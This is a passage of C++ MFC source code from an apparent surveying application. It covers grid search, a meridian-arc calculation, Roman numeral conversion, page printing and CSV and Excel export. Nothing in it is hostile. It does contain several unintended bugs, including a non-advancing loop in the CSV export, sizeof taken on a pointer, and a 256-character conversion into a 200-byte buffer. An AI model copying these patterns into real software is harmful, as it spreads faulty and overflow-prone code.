	for(long r = row; r < rows; r++)
	{
		for(long c = col; c < cols; c++)
		{
			if(Case)
			{
				if(FindString.Compare(table.GetTextMatrix(r, c)) == 0)
				{
					row = r;
					col = c;
					return row;
				}
			}
			else
			{
							
				if(FindString.CompareNoCase(table.GetTextMatrix(r, c)) == 0)
				{
					row = r;
					col = c;
					return row;
				}

			}
	
		}
	}
	
	return -1;

}

extern "C" void WINAPI Calculator(CString& s, CMSFlexGrid* table)
{
	CCalculator cal;
	if(!s.IsEmpty())
		cal.m_Value = cal.m_OrgValue = s;

	if(cal.DoModal() == IDCANCEL)
	{
		if(table == NULL)
		{
			if (!cal.m_OrgValue.IsEmpty())
				s = cal.m_OrgValue;
			else
				s = cal.m_Value;

			return;
		}
	CString ss;
	ss.Format(IDS_CELL_TOCHANGE, table->GetRow(), table->GetCol());
	if(AfxMessageBox(ss, MB_YESNO) == IDYES)
		table->SetText(cal.m_Value);
	}
	s = cal.m_Value;

}

extern "C" long WINAPI GetHeaderCol(CMSFlexGrid* table, CString& header, long headerRow )
{
	int col, nCols = table->GetCols() - 1;

	for(col = nCols; col > -1; col--)
		if(table->GetTextMatrix(headerRow, col) == header)
			return col;
	return -1;
}

extern "C" void WINAPI bparm(double& a0, double& a1, double& a2, double& a4, double& a6, double& a8, double w)
{
	double w4 = w * w;
    double w6 = w * w * w;
    double w8 = w4 * w4;
    a0=1.0-0.75*w*(1.0-(15.0/16.0)*w*(1.0-(35.0/36.0)*w*(1.0-(63.0/64.0)*w*(1.0-0.99*w))));
    a1=0.75*w*(1.0-(25.0/16.0)*w*(1.0-(77.0/60.0)*w*(1.0-(837.0/704.0)*w*(1.0-(2123.0/1860.0)*w))));
    a2=(5.0/8.0)*w*(1.0-(139.0/144.0)*w*(1.0-(1087.0/1112.0)*w*(1.0-(513427.0/521760.0)*w)));
    a4=(35.0/72.0)*w4*(1.0-(125.0/64.0)*w*(1.0-(221069.0/150000.0)*w));
    a6=(105.0/256.0)*w6*(1.0-(1179.0/400.0)*w);
    a8 = (231.0 / 640.0) * w8;
}

extern "C" double WINAPI batlen(double lat, double a, double f)
{
	double W,C,a0,a1,a2,a4,a6,a8;
	double CP,SP, SP2, SP4, SP6, SP8;
	W = (2.0 * f - f * f) / (1.0 - 2.0 * f + f * f);
    C = a / (1.0 - f);
	bparm(a0,a1,a2,a4,a6,a8,W);
    CP = cos(lat);
    SP = sin(lat);
    SP2 = SP * SP;
    SP4 = SP2 * SP2;
    SP6 = SP4 * SP2;
    SP8 = SP4 * SP4;
//computation of B ***
    return a0*C*lat-a1*C*SP*CP*(1.0+a2*SP2+a4*SP4+a6*SP6+a8*SP8);
}

extern "C" void WINAPI Arabic2Romans(CString arabic, CString& romans)
{
	CStringArray roman;
	roman.Add("I");
	roman.Add("II");
	roman.Add("III");
	roman.Add("IV");
	roman.Add("V");
	roman.Add("VI");
	roman.Add("VII");
	roman.Add("VIII");
	roman.Add("IX");
    roman.Add("X");
    roman.Add("XX");
    roman.Add("XXX");
    roman.Add("XL");
    roman.Add("L");
    roman.Add("LX");
	roman.Add("LXX");
    roman.Add("LXXX");
    roman.Add("XC");
    roman.Add("C");
    roman.Add("CC");
    roman.Add("CCC");
    roman.Add("CD");
    roman.Add("D");
    roman.Add("DC");
    roman.Add("DCC");
    roman.Add("DCCC");
	roman.Add("CM");
    roman.Add("M");
	roman.Add("MM");
	roman.Add("MMM");
	roman.Add("ME");
	roman.Add("E");
	roman.Add("EM");
	roman.Add("EMM");
	roman.Add("EMMM");
	roman.Add("MF");

    arabic.TrimLeft();

	int  num, ind = arabic.GetLength();

	for(int n = ind; n > 0; n--)
	{
      num = arabic[ind - n] - '0';
	  if(num == 0)
		continue;
      romans +=roman[9 * (n-1) + (num-1)];
	  romans.TrimRight();
	}

}

extern "C" int WINAPI Romans2Arabic(CString romans)
{
	CStringArray roman;
	CWordArray number;
	CString s1, s2;
	int i, n1,n2, l, sum = 0;

	roman.Add("M");
	roman.Add("D");
	roman.Add("C");
	roman.Add("L");
	roman.Add("X");
    roman.Add("V");
    roman.Add("I");

	number.Add(1000);
	number.Add(500);
	number.Add(100);
	number.Add(50);
	number.Add(10);
    number.Add(5);
    number.Add(1);
	
	l = romans.GetLength();
	while (l > 1)
	{
		s1 = romans[0];
		s2 = romans[1];
		n1 = n2 = 0;
		for(i = 0; i < roman.GetSize(); i++)
		{
			if(s1 == roman[i])
				n1 = number[i];
			if(s2 == roman[i])
				n2 = number[i];
			if(n1 != 0 && n2 != 0)
				break;
		}
		if(n1 < n2)
			sum+=n2-n1;
		else
			sum+=n2+n1;
		romans = romans.Right(romans.GetLength() - 2);
		l = romans.GetLength();
	}

	if(l > 0)
		for(i = 0; i < roman.GetSize(); i++)
		if(romans == roman[i])
			sum+=number[i];

	return sum;

}

extern "C" void WINAPI Arabic2Capital(int number, CString& Capital)
{
		// number = 1, 2, ... returns A, B, C, ... 

		Capital.AppendChar((char)('A' + number - 1)); // A, B, C...
}

extern "C" void WINAPI Arabic2Small(int number, CString& Small)
{
	// number = 1, 2, ... returns a, b, c

		Small.AppendChar((char)('a' + number - 1)); // a, b, c...
}

extern "C" void WINAPI DrawRow(CDC* pDC, CMSFlexGrid& table, int* ColsToPrint, long row)
{
	// row printing engine
	TEXTMETRIC tm;
	pDC->GetTextMetrics(&tm);
	long cxChar = tm.tmAveCharWidth;
	long cxCaps = (tm.tmPitchAndFamily & 1 ? 3 : 2) * cxChar / 2;
	long cyChar = tm.tmHeight + tm.tmExternalLeading;

	CString str;
	int gap = CPrintingColumns::Gap, left = CPrintingColumns::Left;
	int lx, top = CPrintingColumns::Top, ly = top + row;

	for(int i = 0; i < table.GetCols(); i++)
		if(ColsToPrint[i])
		{
		lx = i ? lx + gap*cxChar + cInHd(table, i - 1) * cxCaps : (1 + left)*cxChar;
		if(CPrintingColumns::StartRow + row > table.GetRows() - 1)
			return;
		str = table.GetTextMatrix(CPrintingColumns::StartRow + row, i);
		pDC->TextOut(lx, cyChar * ly, str);
		}
}

extern "C" void PrintBitmap(LPCTSTR filename) {
 CPrintDialog printDlg(FALSE);
 printDlg.GetDefaults(); 
 // Or get from user:
 // if (printDlg.DoModal() == IDCANCEL)   
 //        return; 
 CDC dc;
 if (!dc.Attach(printDlg.GetPrinterDC())) {
  AfxMessageBox(_T("No printer found!")); return;
 } 
 
 dc.m_bPrinting = TRUE; 
 DOCINFO di;    
 // Initialise print document details
 ::ZeroMemory (&di, sizeof (DOCINFO));
 di.cbSize = sizeof (DOCINFO);
 di.lpszDocName = filename; 
 BOOL bPrintingOK = dc.StartDoc(&di); // Begin a new print job 
 // Get the printing extents
 // and store in the m_rectDraw field of a 
 // CPrintInfo object
 CPrintInfo Info;
 Info.SetMaxPage(1); // just one page 
 int maxw = dc.GetDeviceCaps(HORZRES);
 int maxh = dc.GetDeviceCaps(VERTRES); 
 Info.m_rectDraw.SetRect(0, 0, maxw, maxh); 
 for (UINT page = Info.GetMinPage(); page <= 
      Info.GetMaxPage() && bPrintingOK; page++) {
  dc.StartPage();    // begin new page
  Info.m_nCurPage = page;
  CBitmap bitmap;
  // LoadImage does the trick here, it creates a DIB section
  // You can also use a resource here
  // by using MAKEINTRESOURCE() ... etc. 
  if(!bitmap.Attach(::LoadImage(
   ::GetModuleHandle(NULL), filename, IMAGE_BITMAP, 0, 0, 
   LR_LOADFROMFILE | LR_CREATEDIBSECTION | LR_DEFAULTSIZE))) {
    AfxMessageBox(_T("Error loading bitmap!")); return;
   } 
   BITMAP bm;
   bitmap.GetBitmap(&bm);
   int w = bm.bmWidth; 
   int h = bm.bmHeight; 
   // create memory device context
   CDC memDC; 
   memDC.CreateCompatibleDC(&dc);
   CBitmap *pBmp = memDC.SelectObject(&bitmap);
   memDC.SetMapMode(dc.GetMapMode());
   dc.SetStretchBltMode(HALFTONE);
   // now stretchblt to maximum width on page
   dc.StretchBlt(0, 0, maxw, maxh, &memDC, 0, 0, w, h, SRCCOPY); 
   // clean up
   memDC.SelectObject(pBmp);
   bPrintingOK = (dc.EndPage() > 0);   // end page
 } 
 if (bPrintingOK)
   dc.EndDoc(); // end a print job
 else dc.AbortDoc();           // abort job. 
}
extern "C" void WINAPI TablePrints(CMSFlexGrid& table, CDC* pDC, CPrintInfo* pInfo, int* ColsToPrint, CDocument* pDoc, CStringArray& sArray, BOOL adj)
{
	CString s, s0;
	CFont* oldfont;
	CFont font;
//	CPrintingColumns::StartRow = CPrintingColumns::RowsPerPage * (pInfo->m_nCurPage - 1);
	long i, tableHeader = 1;
	if(table.GetCols() == 15)// traverse table
		tableHeader = 3;

//remove blank rows
	for(i = CPrintingColumns::StartRow; table.GetTextMatrix(i, 0L).IsEmpty(); i++)
			CPrintingColumns::StartRow++;

// adjust starting row to start on header
	int AdjustStart = 0;
	if(adj)
	{
		s0 = table.GetTextMatrix(0L, 0L);
	for(i = CPrintingColumns::StartRow; i < CPrintingColumns::StartRow - 10; i--)
	{ 
		s = table.GetTextMatrix(i, 0L);
		if(s == s0)
			break;
		AdjustStart++;
	}
//	CPrintingColumns::StartRow-=CPrintingColumns::AdjustStart;

//	CPrintingColumns::AdjustStart = 0;
	i = CPrintingColumns::StartRow + CPrintingColumns::RowsPerPage -1;
	
	int fa1 = table.GetTextMatrix(i-1, 6L).Find(_T("Area")) == -1;
	int fa2 = table.GetTextMatrix(i, 6L).Find(_T("Area")) == -1;
	int fb = !table.GetTextMatrix(i, 6L).IsEmpty();

			if( fa1 || fa2 || fb)
				for(i = i ; ; i--)
				{ 
					if(table.GetTextMatrix(i, 0L) == s0)
							break;
	//				CPrintingColumns::AdjustStart++;
				}

}
	
	//	if(!font.CreateFontIndirect(&m_pDoc->m_RegFont))
//		return;
	oldfont = pDC->SelectObject(&font);

	PageHeader(pDC, pInfo, pDoc, sArray);
	PageFooter(pDC, pInfo, pDoc, sArray);
	pDC->SetWindowOrg(pInfo->m_rectDraw.left,-pInfo->m_rectDraw.top);
	for(i = 0; i < tableHeader; i++)
		DrawRow(pDC, table, ColsToPrint, i);
	int nRowsForThisPage = 30;//CPrintingColumns::RowsPerPage-CPrintingColumns::AdjustStart - 1;

	for(i = tableHeader; i <= nRowsForThisPage /*, CPrintingColumns::StartRow + i < table.GetRows() - 1*/; i++)
			DrawRow(pDC, table, ColsToPrint, CPrintingColumns::StartRow + i); 

//	CPrintingColumns::StartRow += nRowsForThisPage + 1 - AdjustStart;
	pDC->SelectObject(oldfont);
//	call to this must be followed by CFormView::OnPrint(pDC, pInfo);
	return;
}

extern "C" void WINAPI TablePrint(CMSFlexGrid& table, CDC* pDC, CPrintInfo* pInfo, int* ColsToPrint, CDocument* pDoc, CStringArray& sArray, BOOL adj)
{
	CString s, s0;
	CFont* oldfont;
	CFont font;
	long i, tableHeader = 1;
	if(table.GetCols() == 15)// traverse table
		tableHeader = 3;


	
	oldfont = pDC->SelectObject(&font);

	PageHeader(pDC, pInfo, pDoc, sArray);
	PageFooter(pDC, pInfo, pDoc, sArray);
	pDC->SetWindowOrg(pInfo->m_rectDraw.left,-pInfo->m_rectDraw.top);
	for(i = 0; i < tableHeader; i++)
		DrawRow(pDC, table, ColsToPrint, i);
	for(i = tableHeader; i <= CPrintingColumns::RowsToPrint; i++)
			DrawRow(pDC, table, ColsToPrint, i);

	pDC->SelectObject(oldfont);
//	call to this must be followed by CFormView::OnPrint(pDC, pInfo);
}

extern "C" void WINAPI PageHeader(CDC* pDC, CPrintInfo* pInfo, CDocument* pDoc, CStringArray& sArray)
{
	CString g, s, str, pn, dn;
	BOOL bPn, bDn, bB;
	int nPn, nDn, nHeader = 0, y = 0;// number of headers
	int left = CPrintingColumns::Left, gap = CPrintingColumns::Gap;
	TEXTMETRIC tm;
	pDC->GetTextMetrics(&tm);
	long cxChar = tm.tmAveCharWidth;
	long cyChar = tm.tmHeight + tm.tmExternalLeading;
	long cxCaps = (tm.tmPitchAndFamily & 1 ? 3 : 2) * cxChar / 2;
	CWordArray wa;
	wa.SetSize(99);// for maximum header lines
	int i;
	for(i = 0; i < 99; i++)
		wa[i] = left;
	pn.LoadString(IDS_PAGENO);
	dn.LoadString(IDS_DOCNAME);
	// Specify left text alignment
	pDC->SetTextAlign(TA_LEFT);
	y = pInfo->m_rectDraw.top;

// Print page header strings
	for(i = HEADERITEMS; i < sArray.GetSize(); i++)
	{
	s = sArray[i];
	if(s.Left(1) == _T("H"))
		{
		g = s.Mid(1,2);
		str = s.Right(s.GetLength() - 3);
		nPn = str.Find(pn);// has page number string
		nDn = str.Find(dn);// has document name string
		bPn = nPn != -1;
		bDn = nDn != -1;
		bB = bPn  && bDn;// has both
		if(bB)
		{
			if(nPn < nDn)// page number leading
			{
				str.LoadString(IDS_PAGEANDDOC);
				s.Format(str, pInfo->m_nCurPage, pDoc->GetTitle());
				str = s;
			}
			else // document name leading
			{
				str.LoadString(IDS_DOCANDPAGE);
				s.Format(str, pDoc->GetTitle(), pInfo->m_nCurPage);
				str = s;
			}
		}
		else if(bDn)
		{
			str.LoadString(IDS_DOCUMENTONLY);
			s.Format(str, pDoc->GetTitle());
			str = s;
		}
		else if(bPn)
		{
			str.LoadString(IDS_PAGEONLY);
			s.Format(str, pInfo->m_nCurPage);
			str = s;
		}
		y = s2i(g)*cyChar;
		pDC->TextOut(wa[s2i(g)]*cxCaps, y, str);  //
		wa[s2i(g)]+=str.GetLength() + gap;
		nHeader++;
		}
		pInfo->m_rectDraw.top = y;
	}
}

extern "C" void WINAPI PageFooter(CDC* pDC, CPrintInfo* pInfo, CDocument* pDoc, CStringArray& sArray)
{
	CString g, s, str, pn, dn, upperline, lowerline;
	BOOL bPn, bDn, bB, bUl, bLl;
	int nPn, nDn, nFooter = 0, y = 0;// number of footers
	int left = CPrintingColumns::Left, gap = CPrintingColumns::Gap;
	TEXTMETRIC tm;
	pDC->GetTextMetrics(&tm);
	long cxChar = tm.tmAveCharWidth;
	long cyChar = tm.tmHeight + tm.tmExternalLeading;
	long cxCaps = (tm.tmPitchAndFamily & 1 ? 3 : 2) * cxChar / 2;
	int i;
	CWordArray wa;
	wa.SetSize(99);// for maximum header lines
	for( i = 0; i < 99; i++)
		wa[i] = left;// no of chars 
	upperline.LoadString(IDS_UPPER_LINE);
	lowerline.LoadString(IDS_LOWER_LINE);
	pn.LoadString(IDS_PAGENO);
	dn.LoadString(IDS_DOCNAME);
// Specify left text alignment
	pDC->SetTextAlign(TA_LEFT);
	y = pInfo->m_rectDraw.bottom ;        // line 1/10th in. 

// Print page footer strings
	for(i = HEADERITEMS; i < sArray.GetSize(); i++)
	{
	s = sArray[i];
		if(s.Left(1) == _T("F"))
		{
		g = s.Mid(1,2);
		str = s.Right(s.GetLength() - 3);
		nPn = str.Find(pn);// has page number string
		nDn = str.Find(dn);// has document name string
		bUl = str.Find(upperline) != -1;
		bLl = str.Find(lowerline) != -1;

		bPn = nPn != -1;
		bDn = nDn != -1;
		bB = bPn  && bDn;// has both
		if(bB)
		{
			if(nPn < nDn)// page number leading
			{
				str.LoadString(IDS_PAGEANDDOC);
				s.Format(str, pInfo->m_nCurPage, pDoc->GetTitle());
				str = s;
			}
			else // document name leading
			{
				str.LoadString(IDS_DOCANDPAGE);
				s.Format(str, pDoc->GetTitle(), pInfo->m_nCurPage);
				str = s;
			}
		}
		else if(bDn)
			{
			str.LoadString(IDS_DOCUMENTONLY);
			s.Format(str, pDoc->GetTitle());
			str = s;
			}
		else if(bPn)
			{
			str.LoadString(IDS_PAGEONLY);
			s.Format(str, pInfo->m_nCurPage);
			str = s;
			}
		else if(bUl)
			{
				;
			}
		else if(bLl)
			{
				;
			}
			 
		}
		y =s2i(g)*cyChar;
		pDC->TextOut(wa[s2i(g)]*cxCaps, y, str);  // 1/4 inch from bottom
		wa[s2i(g)]+=str.GetLength() + gap;
		}
		pInfo->m_rectDraw.bottom -= y;
	}

extern "C" void BeginPrinting(CDC* pDC, CPrintInfo* pInfo, CMSFlexGrid& table, LISTTYPES ListType)
{
	
	CPrintingColumns::StartRow = 0;
	int nPages = 0, ns=0, ne=0; 
	if(ListType == parcelation)
	{
		while(table.GetRows() > ne+2)
		{
			GetPlotBound(table, ns, ne, parcelation);
			ns=ne;
			nPages++;
		}
	//	nPages++;
	}
	else
		nPages = table.GetRows() / CPrintingColumns::RowsPerPage + (table.GetRows() % 
		CPrintingColumns::RowsPerPage > 0);


	pInfo->SetMinPage(1);
	pInfo->SetMaxPage(nPages);
}

extern "C" void TableColumnWidths(CMSFlexGrid& table, CStringArray& sArray, CWordArray& wArray)
{
	long r, i, nCols = table.GetCols();
//	if(wArray.GetSize() == 0)
//	{
		sArray.SetSize(nCols);
		wArray.SetSize(2 * nCols + 1);
		int nFixed = table.GetFixedRows();

		if(nFixed > 1)
		{
			for(i = 0; i < nCols; i++)
			{
				for(r = 0; r < nFixed; r++)
					sArray[i] += table.GetTextMatrix(r, i) + " ";
				sArray[i].TrimLeft();
				sArray[i].TrimRight();

				wArray[i] = sArray[i].GetLength() * 40;
				wArray[i + nCols + 1] = TRUE;
			}
		}
		else
		{
			for(i = 0; i < nCols; i++)
			{
				sArray[i] = table.GetTextMatrix(0L, i);
				wArray[i] = cInHd(table, i) * 80 == 0 ? 800 : cInHd(table, i) * 80;
				wArray[i + nCols + 1] = TRUE;
			}
		}
			//extra for RowsPerPage default to 20
		wArray[nCols] = 40;
//	}
	for(i = 0; i < nCols; i++)
		table.SetColWidth (i, wArray[i]);
}

extern "C" void GetTableCopy(CMSFlexGrid& tTable, CMSFlexGrid* sTable)
{
//	intialise tTable with sTable
	int i, j;
	tTable.SetRows(sTable->GetRows());
	tTable.SetCols(sTable->GetCols());
	for(i = 0; i < tTable.GetRows(); i++)
	{
		sTable->SetRow(i);tTable.SetRow(i);
		for(j=0; j < sTable->GetCols(); j++)
		{
			sTable->SetCol(j);tTable.SetCol(j);
			tTable.SetText(sTable->GetText());
		}
	}
}
int ItsInArray(int* pArray, int& i);
int ItsInArray(int* pArray, int& i)
{
	int n = sizeof(pArray) / sizeof(int);
	for(int j = 0; j < n; j++)
		if(pArray[j] == i)
			return i;
	return 0;
}
extern "C" void WriteCSV(CMSFlexGrid& grid, long FroRow, long ToRow, CWordArray& selectedColumns, long inc, bool all)
{
// write a csv data file
// line 1
// pointID, X,Y,Z, lat, long in any order
// line 2/4 onwards
// values

// open a file
	// get file dialog to open the data file
	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_CREATEPROMPT | OFN_NOCHANGEDIR;

//	static TCHAR BASED_CODE szFilter[] = _T("csv Files (*.csv)|*.csv|") _T("Text Files (*.txt)|*.txt|All Files (*.*;*.*)|")
//   _T("*.xlc; *.xls|All Files (*.*)|*.*||");
	
	CFileDialog  myFileDlg(TRUE, _T("csv"), _T("xyzOutput.csv"),dwFlags,_T("CSV Files (*.csv)|*.csv|Text Files (*.txt)|*.txt|All Files (*.*)|*.*||"));
	myFileDlg.m_ofn.lpstrTitle = _T("Opening CSV File");
	myFileDlg.DoModal();
	CString myFile = myFileDlg.GetPathName();
	CCSVFile csvfile(myFile, CCSVFile::modeWrite);

	CStringArray sArray;
//	CString str;
	if(selectedColumns.GetSize() >= 1)
	{
		
		long row = all? 0:FroRow;
		while(row <= ToRow)// Add the values to file
		{
			for(int i=0; i < selectedColumns.GetSize(); i++)
				sArray.Add(grid.GetTextMatrix(row, (long)i));
			csvfile.WriteData(sArray);
			sArray.SetSize(0);
			row +=inc;
		}
	}
	else
	{// export all to csv
		for (int r = 0; r < grid.GetRows(); r+=inc)
		{
			for (int c = 0; c < grid.GetCols(); c++)
				sArray.Add(grid.GetTextMatrix(r, c));// add all col headers
		csvfile.WriteData(sArray);
		sArray.SetSize(0);
		}
		return;
	}
}
extern "C" void ExportTableToExcel(CWordArray& selectedColumns, CMSFlexGrid* exTable, long iStart, long iEnd)
{

	if(!exTable)
	{
		MessageBox(NULL, _T("First open document and populate your data table"), _T("Undefined data table"), 0x10010);
		return;
	}

	   // Initialize COM for this thread...
   CoInitialize(NULL);

   // Get CLSID for our server...
   CLSID clsid;
   HRESULT hr = CLSIDFromProgID(L"Excel.Application", &clsid);

   if(FAILED(hr)) {

	      ::MessageBox(NULL, _T("CLSIDFromProgID() failed"), _T("Error"), 0x10010);
	      return;
	   }
	
	   // Start server and get IDispatch...
	   IDispatch *pXlApp;
	   hr = CoCreateInstance(clsid, NULL, CLSCTX_LOCAL_SERVER, IID_IDispatch, (void **)&pXlApp);
	   if(FAILED(hr)) {
	      ::MessageBox(NULL, _T("Excel not registered properly"), _T("Error"), 0x10010);
	      return;
	   }
	
	   // Make it visible (i.e. app.visible = 1)
	   {
	
	      VARIANT x;

	      x.vt = VT_I4;
	      x.lVal = 1;
	      AutoWrapper(DISPATCH_PROPERTYPUT, NULL, pXlApp, L"Visible", 1, x);
	   }
	
	   // Get Workbooks collection
	   IDispatch *pXlBooks;
	   {
	      VARIANT result;
	      VariantInit(&result);
	      AutoWrapper(DISPATCH_PROPERTYGET, &result, pXlApp, L"Workbooks", 0);
	      pXlBooks = result.pdispVal;
	   }
	
	   // Call Workbooks.Add() to get a new workbook...
	   IDispatch *pXlBook;
	   {
	      VARIANT result;
	      VariantInit(&result);
	      AutoWrapper(DISPATCH_PROPERTYGET, &result, pXlBooks, L"Add", 0);
	      pXlBook = result.pdispVal;
	   }
	   	   
	   
// Create a  safearray of variants...
//	   VARIANT arr;
	VARIANT arr;
	long rows = iEnd == 0 ? exTable->GetRows() : iEnd;
    long iRow = iStart == 0 ? 0 : iStart; 
	long cols = 0;
	
	if( (cols = (long)selectedColumns.GetSize()) != 0)
	   {
		arr.vt = VT_ARRAY | VT_VARIANT;
		{
	      SAFEARRAYBOUND sab[2];
		  sab[0].lLbound = 1; sab[0].cElements = rows;
		  sab[1].lLbound = 1; sab[1].cElements = cols;
	      arr.parray = SafeArrayCreate(VT_VARIANT, 2, sab);
		}

	   // Fill safearray with some values...
		for(int i=iRow; i<rows; i++) {// Title headers first
		   for(int j=0; j<cols; j++) {
	         // Create entry value for (i,j)
	         VARIANT tmp;
			 tmp.vt = VT_BSTR;// will always come as string
			 tmp.bstrVal = exTable->GetTextMatrix(i, selectedColumns[j]).AllocSysString();
	         // Add to safearray...
	         long indices[] = {i+1,j+1};
	         SafeArrayPutElement(arr.parray, indices, (void *)&tmp);
	      }
		}
	   }
	   else
	   {
		long cols = exTable->GetCols();
	
	   // Create a  safearray of variants...
//	   VARIANT arr;
		arr.vt = VT_ARRAY | VT_VARIANT;
		{
	      SAFEARRAYBOUND sab[2];
		  sab[0].lLbound = 1; sab[0].cElements = rows;
		  sab[1].lLbound = 1; sab[1].cElements = cols;
	      arr.parray = SafeArrayCreate(VT_VARIANT, 2, sab);
		}
	   // Fill safearray with some values...
		for(int i=iRow; i<rows; i++) {// Title headers first
		   for(int j=0; j<cols; j++) {
	         // Create entry value for (i,j)
	         VARIANT tmp;
			 tmp.vt = VT_BSTR;// will always come as string
			 tmp.bstrVal = exTable->GetTextMatrix(i, j).AllocSysString();
	         // Add to safearray...
	         long indices[] = {i+1,j+1};
	         SafeArrayPutElement(arr.parray, indices, (void *)&tmp);
	      }
		}
	   }
	
	   // Get ActiveSheet object
	   IDispatch *pXlSheet;
	   {
	      VARIANT result;
	      VariantInit(&result);
	      AutoWrapper(DISPATCH_PROPERTYGET, &result, pXlApp, L"ActiveSheet", 0);
	      pXlSheet = result.pdispVal;
	   }
	
	   // Get Range object for the Range A1:O15...
	   IDispatch *pXlRange;
	   {
	      VARIANT parm;
	      parm.vt = VT_BSTR;
		  CString ps;
		  ps.Format(_T("%s%03d"), _T("A1:"),rows);
		  char c = 'A' + (int)cols - 1;
		  ps.Insert(3,c);
		  parm.bstrVal = ps.AllocSysString();
	
	      VARIANT result;
	      VariantInit(&result);
	      AutoWrapper(DISPATCH_PROPERTYGET, &result, pXlSheet, L"Range", 1, parm);
	      VariantClear(&parm);
	
	      pXlRange = result.pdispVal;
	   }
	
	   // Set range with our safearray...
	   AutoWrapper(DISPATCH_PROPERTYPUT, NULL, pXlRange, L"Value", 1, arr);
	
	   // Wait for user...
	//   ::MessageBox(NULL, "All done.", "Notice", 0x10000);
	
	   // Set .Saved property of workbook to FALSE so we are prompted
	   // to save when we tell Excel to quit...
	   {
	      VARIANT x;
	      x.vt = VT_I4;
	      x.lVal = 0;
	      AutoWrapper(DISPATCH_PROPERTYPUT, NULL, pXlBook, L"Saved", 1, x);
	   }
	
	   // Tell Excel to quit (i.e. App.Quit)
	   AutoWrapper(DISPATCH_METHOD, NULL, pXlApp, L"Quit", 0);
	
	   // Release references...
	   pXlRange->Release();
	   pXlSheet->Release();
	   pXlBook->Release();
	   pXlBooks->Release();
	   pXlApp->Release();
	   VariantClear(&arr);
	
	   // Uninitialize COM for this thread...
	   CoUninitialize();

	   return;
	}
extern "C" void ExportTableToCSV(CMSFlexGrid& sTable, BOOL trav)
	{
		// write a csv data file
		// line 1
		// X,Y,Z
		// line 2 onwards
		// x,y,z values
		CString str;

		// open a file
		// get file dialog to open the data file
		DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_CREATEPROMPT | OFN_NOCHANGEDIR;

		CFileDialog  myFileDlg(TRUE, _T("csv"), _T("xyzOutput.csv"), dwFlags, _T("Coodinate Files (*.txt)|*.txt|All Files (*.*)|*.*||"));
		myFileDlg.m_ofn.lpstrTitle = _T("Opening CSV File");

		myFileDlg.DoModal();
		CString myFile = myFileDlg.GetPathName();

		CCSVFile csvfile(myFile, CCSVFile::modeWrite);
		CStringArray sArray;

		long northingColsT, eastingColsT, heightColsT, pointIDColsT;

		int rs, n = 0, ri = 1;

		if (trav)
		{
			pointIDColsT = 1;
			sArray.Add("pointID");// add pointID
			str.Format(IDS_NORTHING_HEADER);
			sArray.Add(str);// add northing col
			northingColsT = 11;
			str.Format(IDS_EASTING_HEADER);
			sArray.Add(str);// add esting col
			eastingColsT = 12;
			str.Format(IDS_HEIGHT_HEADER);
			sArray.Add(str);// add height col
			heightColsT = GetHeaderCol(&sTable, str, 0L);
			ri = 3;
		}
		else
		{
			// get headers
			pointIDColsT = 0;
			sArray.Add("pointID");// add pointID
			str.Format(IDS_NORTHING_HEADER);
			sArray.Add(str);// add northing col
			northingColsT = GetHeaderCol(&sTable, str, 0L);
			str.Format(IDS_EASTING_HEADER);
			sArray.Add(str);// add esting col
			eastingColsT = GetHeaderCol(&sTable, str, 0L);
			str.Format(IDS_HEIGHT_HEADER);
			heightColsT = GetHeaderCol(&sTable, str, 0L);
			sArray.Add(str);// add height col
		}

		csvfile.WriteData(sArray);
		sArray.SetSize(0);
		for (rs = ri; rs < sTable.GetRows(); rs = +ri)
		{// copy Z, N, E
			if (!(str = sTable.GetTextMatrix(rs, pointIDColsT)).IsEmpty())
				sArray.Add(str);
			if (!(str = sTable.GetTextMatrix(rs, heightColsT)).IsEmpty())
				sArray.Add(str);
			if (!(str = sTable.GetTextMatrix(rs, northingColsT)).IsEmpty())
				sArray.Add(str);
			if (!(str = sTable.GetTextMatrix(rs, eastingColsT)).IsEmpty())
				sArray.Add(str);
			csvfile.WriteData(sArray);
			sArray.SetSize(0);
		}
		return;

	}
extern "C" void ImportCSVToTable(CMSFlexGrid& grid, long FroRow, long ToRow, long inc, CStringArray& FirstHeaderRow, bool all)
	{
	// write a csv data file
	// line 1
	// pointID, X,Y,Z, lat, long in any order
	// line 2/4 onwards
	// values

	// open a file
	// get file dialog to open the data file
	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_CREATEPROMPT | OFN_NOCHANGEDIR;

	CFileDialog  myFileDlg(TRUE, _T("csv"), _T("xyzOutput.csv"), dwFlags, _T("CSV Files (*.csv)|*.csv|Text Files (*.txt)|*.txt|All Files (*.*)|*.*||"));
	myFileDlg.m_ofn.lpstrTitle = _T("Opening CSV File");
	myFileDlg.DoModal();
	CString myFile = myFileDlg.GetPathName();
	CCSVFile csvfile(myFile, CCSVFile::modeRead);

	int iStart = FroRow;
	int iEnd = ToRow;
	if (all)
	{
		iStart = 0;
		iEnd = grid.GetRows();
	}
	CStringArray sArray;
	// import all to table
		for (int r = iStart; r < iEnd; r += inc)
		{
			csvfile.ReadData(sArray);
			if (r == iStart)
			{
				if (FirstHeaderRow[r] != sArray[r])
				{
					AfxMessageBox(_T("Header Text Of Import Not Matching, Import terminated"));
					return;
				}
			}
			for (int c = 0; c < grid.GetCols(); c++)
				grid.SetTextMatrix(r, c, sArray[c]);// write to all col
			sArray.SetSize(0);
		}
		return;
	

}
// AutoWrap() - Automation helper function...
// int autoType DISPATCH_PROPERTYPUT, DISPATCH_PROPERTYGET, DISPATCH_METHOD
// VARIANT *pVResult for PROPERTYGET, NULL OTHERWISE
// IDispatch *pDisp ServerName
// LPOLESTR ptName name passed, usually method like "Add", saved
// int cArg.... variable arguments as {0,1} VARIANT Type for 1
extern "C" HRESULT AutoWrapper(int autoType, VARIANT *pvResult, IDispatch *pDisp, LPOLESTR ptName, int cArgs...) {
	    // Begin variable-argument list...
	    va_list marker;
	    va_start(marker, cArgs);
	
	    if(!pDisp) {
	        MessageBox(NULL, _T("NULL IDispatch passed to AutoWrap()"), _T("Error"), 0x10010);
	        _exit(0);
	    }
	
	    // Variables used...
	    DISPPARAMS dp = { NULL, NULL, 0, 0 };
	    DISPID dispidNamed = DISPID_PROPERTYPUT;
	    DISPID dispID;
	    HRESULT hr;
	    char buf[200];
	    char szName[200];
	
			USES_CONVERSION;
    
	    // Convert down to ANSI
	    WideCharToMultiByte(CP_ACP, 0, ptName, -1, szName, 256, NULL, NULL);
	    
	    // Get DISPID for name passed...
